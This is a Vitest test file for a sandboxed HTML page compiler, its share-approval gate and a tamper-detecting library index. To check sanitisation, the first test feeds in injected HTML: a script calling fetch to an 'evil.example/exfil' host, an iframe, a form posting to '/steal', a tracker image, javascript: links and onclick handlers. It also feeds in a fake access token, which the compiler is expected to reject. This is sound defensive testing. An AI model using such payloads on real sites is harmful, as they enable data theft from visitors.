import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import { afterEach, describe, expect, it } from "vitest";
import { BotLibraryIndex } from "../../src/bots/pages/bot-library-index";
import {
  computePageLineDiff,
  computePageShareApprovalDigest,
  type PageApprovalConsumePort,
} from "../../src/bots/pages/page-approval-gate";
import { PageStore } from "../../src/bots/pages/page-store";
import {
  compileSandboxedPage,
  PageCompileError,
  sha256Hex,
  verifyCompiledPageBundle,
} from "../../src/bots/pages/sandboxed-page-compiler";

const tempDirs: string[] = [];

function makeTempHome(): string {
  const dir = mkdtempSync(join(tmpdir(), "afdesk-p45-3b-"));
  tempDirs.push(dir);
  return dir;
}

afterEach(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) rmSync(dir, { recursive: true, force: true });
  }
});

function createRecordingApprovalPort(validDigestSet: Set<string>): {
  port: PageApprovalConsumePort;
  consumed: string[];
} {
  const consumed: string[] = [];
  const usedIds = new Set<string>();
  return {
    consumed,
    port: {
      consumeShareApproval(params) {
        if (usedIds.has(params.approvalId)) {
          return { ok: false, reason: "approval_already_consumed" };
        }
        if (!validDigestSet.has(params.payloadSha256)) {
          return { ok: false, reason: "approval_digest_mismatch" };
        }
        usedIds.add(params.approvalId);
        consumed.push(params.approvalId);
        return { ok: true };
      },
    },
  };
}

describe("P4.5-3B SandboxedPageCompiler, W8 Share Approval & BotLibraryIndex", () => {
  it("compiles html_subset stripping dangerous tags/events/urls, converting links to inert spans, and blocking secrets", () => {
    const bundle = compileSandboxedPage({
      pageId: "page-html-1",
      botId: "bot-cafe",
      version: 1,
      title: "Safe Report",
      sourceKind: "html_subset",
      htmlSource: [
        '<section class="card" onclick="alert(1)">',
        "<script>fetch('https://evil.example/exfil')</script>",
        '<iframe src="https://evil.example"></iframe>',
        '<object data="x"></object><embed src="y"><form action="/steal"><input></form>',
        '<base href="https://evil.example"><meta http-equiv="refresh" content="0;url=evil">',
        '<img src="https://evil.example/tracker.png" alt="remote">',
        '<img src="data:image/png;base64,iVBORw0KGgo=" alt="local">',
        '<a href="https://docs.example/guide">Read Guide</a>',
        '<a href="javascript:alert(2)">Bad Link</a>',
        "</section>",
      ].join(""),
      assets: [],
    });

    expect(bundle.sandboxAttr).toBe("");
    expect(bundle.cspHeader).toContain("default-src 'none'");
    expect(bundle.cspHeader).toContain("img-src data: blob:");
    expect(bundle.cspHeader).toContain(`style-src 'sha256-${bundle.styleSha256}'`);
    expect(bundle.cspHeader).toContain("connect-src 'none'");
    expect(bundle.html).not.toContain("<script");
    expect(bundle.html).not.toContain("<iframe");
    expect(bundle.html).not.toContain("<object");
    expect(bundle.html).not.toContain("<embed");
    expect(bundle.html).not.toContain("<form");
    expect(bundle.html).not.toContain("<base");
    expect(bundle.html).not.toContain("onclick");
    expect(bundle.html).not.toContain("tracker.png");
    expect(bundle.html).toContain("data:image/png;base64,iVBORw0KGgo=");
    expect(bundle.html).toContain('data-inert-href="https://docs.example/guide"');
    expect(bundle.html).toContain('data-inert-href="blocked:unsafe-scheme"');
    expect(bundle.inertLinks).toHaveLength(2);
    expect(verifyCompiledPageBundle(bundle).ok).toBe(true);

    expect(() =>
      compileSandboxedPage({
        pageId: "page-secret",
        botId: "bot-cafe",
        version: 1,
        title: "Leaky Page",
        sourceKind: "html_subset",
        htmlSource: "<p>Token ghp_abcdefghijklmnopqrstuvwxyz123456</p>",
        assets: [],
      }),
    ).toThrow(PageCompileError);
  });

  it("compiles page_blocks_v1 (KpiGrid, DataTable, SvgChart, Callout, TabsCssOnly, SlideDeck cqw)", () => {
    const bundle = compileSandboxedPage({
      pageId: "page-pos-1",
      botId: "bot-cafe",
      version: 1,
      title: "Cafe POS",
      sourceKind: "page_blocks_v1",
      blocksSpec: {
        schemaVersion: "page_blocks_v1",
        title: "Cafe POS Dashboard",
        blocks: [
          {
            kind: "KpiGrid",
            items: [{ id: "rev", label: "Daily Revenue", value: 350, unit: "USD" }],
          },
          {
            kind: "DataTable",
            columns: [
              { key: "date", label: "Date", dataType: "date", filterable: true, sortable: true },
              {
                key: "amount",
                label: "Amount",
                dataType: "number",
                filterable: true,
                sortable: true,
              },
            ],
            maxPreviewRows: 50,
          },
          {
            kind: "SvgChart",
            title: "Sales by Day",
            chartType: "bar",
            points: [
              { label: "Mon", value: 150 },
              { label: "Tue", value: 200 },
            ],
            width: 320,
            height: 120,
          },
          { kind: "Callout", tone: "success", title: "Checked", body: "Totals match POS CSV." },
          {
            kind: "TabsCssOnly",
            tabs: [{ id: "t1", label: "Summary", body: "Two days recorded." }],
          },
          {
            kind: "SlideDeck",
            aspectRatio: "16/9",
            slides: [{ id: "s1", heading: "Highlights", body: "Espresso up 18%" }],
          },
        ],
      },
      dataSnapshot: {
        dateColumn: "date",
        columns: [
          { key: "date", label: "Date", dataType: "date", filterable: true, sortable: true },
          { key: "amount", label: "Amount", dataType: "number", filterable: true, sortable: true },
        ],
        rows: [
          { date: "2026-11-20", amount: 150 },
          { date: "2026-11-21", amount: 200 },
        ],
        declaredKpis: [
          {
            id: "rev",
            label: "Daily Revenue",
            column: "amount",
            op: "sum",
            expectedValue: 350,
            tolerance: 0.01,
          },
        ],
      },
      assets: [],
    });

    expect(bundle.html).toContain("<svg viewBox=");
    expect(bundle.html).toContain('<details class="p45-tab" open>');
    expect(bundle.css).toContain("container-type:inline-size");
    expect(bundle.css).toContain("cqw");
    expect(verifyCompiledPageBundle(bundle).ok).toBe(true);
  });

  it("enforces W8 NULL-safe SQLite CHECK, 11-field share approval, v1 diff vs empty string, ACL, and instant revocation", () => {
    const home = makeTempHome();
    const db = new DatabaseSync(":memory:");
    const store = new PageStore(db, home);

    expect(() =>
      db
        .prepare(
          `INSERT INTO bot_pages (
            page_id, bot_id, owner_id, title, source_kind, current_version,
            approved_version, visibility, allowed_readers_json, share_approval_id, share_approval_digest,
            bundle_path, compiled_sha256, source_sha256, data_snapshot_sha256, assets_sha256,
            style_sha256, compiler_version, created_at, updated_at
          ) VALUES (
            'bad-null-share', 'bot-1', 'owner-1', 'Bypass', 'html_subset', 1,
            NULL, 'link', '[]', NULL, NULL,
            '/tmp/x.json', ?, ?, ?, ?, 'style', 'p45-page-compiler/1', 1, 1
          )`,
        )
        .run("a".repeat(64), "b".repeat(64), "c".repeat(64), "d".repeat(64)),
    ).toThrow(/CHECK constraint failed/i);

    expect(() =>
      db
        .prepare(
          `INSERT INTO bot_pages (
            page_id, bot_id, owner_id, title, source_kind, current_version,
            approved_version, visibility, allowed_readers_json, share_approval_id, share_approval_digest,
            bundle_path, compiled_sha256, source_sha256, data_snapshot_sha256, assets_sha256,
            style_sha256, compiler_version, created_at, updated_at
          ) VALUES (
            'bad-empty-people', 'bot-1', 'owner-1', 'Bypass', 'html_subset', 1,
            1, 'people', '[]', 'apr-1', ?,
            '/tmp/x.json', ?, ?, ?, ?, 'style', 'p45-page-compiler/1', 1, 1
          )`,
        )
        .run("e".repeat(64), "a".repeat(64), "b".repeat(64), "c".repeat(64), "d".repeat(64)),
    ).toThrow(/CHECK constraint failed/i);

    const saved = store.saveCompiledPage({
      ownerId: "owner-1",
      compileInput: {
        pageId: "page-w8",
        botId: "bot-cafe",
        title: "Board Deck",
        sourceKind: "html_subset",
        htmlSource: "<p>Quarter 4 revenue</p>",
        assets: [],
      },
      nowMs: 1000,
    });

    expect(
      store.readPageForViewer({
        pageId: "page-w8",
        viewerId: "alice",
        isOwner: false,
        nowMs: 1001,
      }),
    ).toEqual({ status: 403, ok: false, reason: "page_private" });

    const digestV1 = computePageShareApprovalDigest({
      pageId: saved.record.pageId,
      version: 1,
      baseVersion: 0,
      sourceSha256: saved.record.sourceSha256,
      dataSnapshotSha256: saved.record.dataSnapshotSha256,
      compiledSha256: saved.record.compiledSha256,
      assetsSha256: saved.record.assetsSha256,
      styleSha256: saved.record.styleSha256,
      compilerVersion: saved.record.compilerVersion,
      visibility: "people",
      allowedReaders: ["bob", "alice"],
    });
    const wrongDigest = computePageShareApprovalDigest({
      pageId: saved.record.pageId,
      version: 1,
      baseVersion: 0,
      sourceSha256: saved.record.sourceSha256,
      dataSnapshotSha256: saved.record.dataSnapshotSha256,
      compiledSha256: saved.record.compiledSha256,
      assetsSha256: saved.record.assetsSha256,
      styleSha256: saved.record.styleSha256,
      compilerVersion: saved.record.compilerVersion,
      visibility: "people",
      allowedReaders: ["alice"],
    });
    expect(wrongDigest).not.toBe(digestV1);

    const { port, consumed } = createRecordingApprovalPort(new Set([digestV1]));
    const shared = store.sharePage({
      pageId: "page-w8",
      ownerId: "owner-1",
      visibility: "people",
      allowedReaders: ["bob", "alice", "bob"],
      approvalId: "apr-share-1",
      expiresAt: 5000,
      nowMs: 1100,
      approvalPort: port,
    });
    expect(shared.ok).toBe(true);
    if (!shared.ok) return;
    expect(consumed).toEqual(["apr-share-1"]);
    expect(shared.record.allowedReaders).toEqual(["alice", "bob"]);
    expect(shared.lineDiff.every((h) => h.kind === "added")).toBe(true);
    expect(computePageLineDiff("", saved.bundle.html).length).toBeGreaterThan(0);

    const aliceRead = store.readPageForViewer({
      pageId: "page-w8",
      viewerId: "alice",
      isOwner: false,
      nowMs: 2000,
    });
    expect(aliceRead.status).toBe(200);
    const malloryRead = store.readPageForViewer({
      pageId: "page-w8",
      viewerId: "mallory",
      isOwner: false,
      nowMs: 2000,
    });
    expect(malloryRead).toEqual({ status: 403, ok: false, reason: "reader_not_allowed" });
    const expiredRead = store.readPageForViewer({
      pageId: "page-w8",
      viewerId: "alice",
      isOwner: false,
      nowMs: 5000,
    });
    expect(expiredRead).toEqual({ status: 410, ok: false, reason: "page_share_expired" });

    store.revokePageShare({ pageId: "page-w8", ownerId: "owner-1", nowMs: 2500 });
    const revokedRead = store.readPageForViewer({
      pageId: "page-w8",
      viewerId: "alice",
      isOwner: false,
      nowMs: 2600,
    });
    expect(revokedRead).toEqual({ status: 410, ok: false, reason: "page_share_revoked" });
  });

  it("indexes Pages, Files, and Apps in BotLibraryIndex and detects 1-byte disk tampering as TAMPERED", () => {
    const home = makeTempHome();
    const db = new DatabaseSync(":memory:");
    const store = new PageStore(db, home);
    const saved = store.saveCompiledPage({
      ownerId: "owner-1",
      compileInput: {
        pageId: "page-lib-1",
        botId: "bot-cafe",
        title: "Menu Analysis",
        sourceKind: "html_subset",
        htmlSource: "<p>Latte margin 72%</p>",
        assets: [],
      },
      nowMs: 3000,
    });

    const deliverableFile = join(home, "deliverable.txt");
    writeFileSync(deliverableFile, "verified-csv-bytes", "utf8");
    const deliverableHash = sha256Hex("verified-csv-bytes");

    db.exec(`
      CREATE TABLE bot_deliverables (
        deliverable_id TEXT PRIMARY KEY,
        bot_id TEXT NOT NULL,
        title TEXT NOT NULL,
        state TEXT NOT NULL,
        artifact_sha256 TEXT,
        vault_path TEXT,
        byte_length INTEGER,
        updated_at INTEGER NOT NULL
      );
      CREATE TABLE bot_workflows (
        workflow_id TEXT PRIMARY KEY,
        bot_id TEXT NOT NULL,
        title TEXT NOT NULL,
        status TEXT NOT NULL,
        definition_sha256 TEXT,
        updated_at INTEGER NOT NULL
      );
    `);
    db.prepare(
      "INSERT INTO bot_deliverables VALUES ('deliv-1', 'bot-cafe', 'POS CSV', 'SEALED', ?, ?, ?, 3100)",
    ).run(deliverableHash, deliverableFile, 18);
    db.prepare(
      "INSERT INTO bot_workflows VALUES ('wf-1', 'bot-cafe', 'Daily Rollup', 'owner_approved', ?, 3200)",
    ).run("f".repeat(64));

    const index = new BotLibraryIndex(db, home);
    const initial = index.query({ botId: "bot-cafe" });
    expect(initial).toHaveLength(3);
    expect(initial.find((e) => e.id === "page-lib-1")?.integrity).toBe("DRAFT");
    expect(initial.find((e) => e.id === "deliv-1")?.integrity).toBe("SEALED");
    expect(initial.find((e) => e.id === "wf-1")?.integrity).toBe("SEALED");

    const rawBundle = JSON.parse(readFileSync(saved.record.bundlePath, "utf8")) as { html: string };
    rawBundle.html = rawBundle.html.replace("72%", "99%");
    writeFileSync(saved.record.bundlePath, JSON.stringify(rawBundle), "utf8");
    writeFileSync(deliverableFile, "tampered-csv-bytes", "utf8");

    const afterTamper = index.query({ botId: "bot-cafe" });
    expect(afterTamper.find((e) => e.id === "page-lib-1")?.integrity).toBe("TAMPERED");
    expect(afterTamper.find((e) => e.id === "deliv-1")?.integrity).toBe("TAMPERED");
    expect(
      store.readPageForViewer({
        pageId: "page-lib-1",
        viewerId: "owner-1",
        isOwner: true,
        nowMs: 3500,
      }),
    ).toEqual({ status: 409, ok: false, reason: "compiled_html_hash_mismatch" });
  });
});
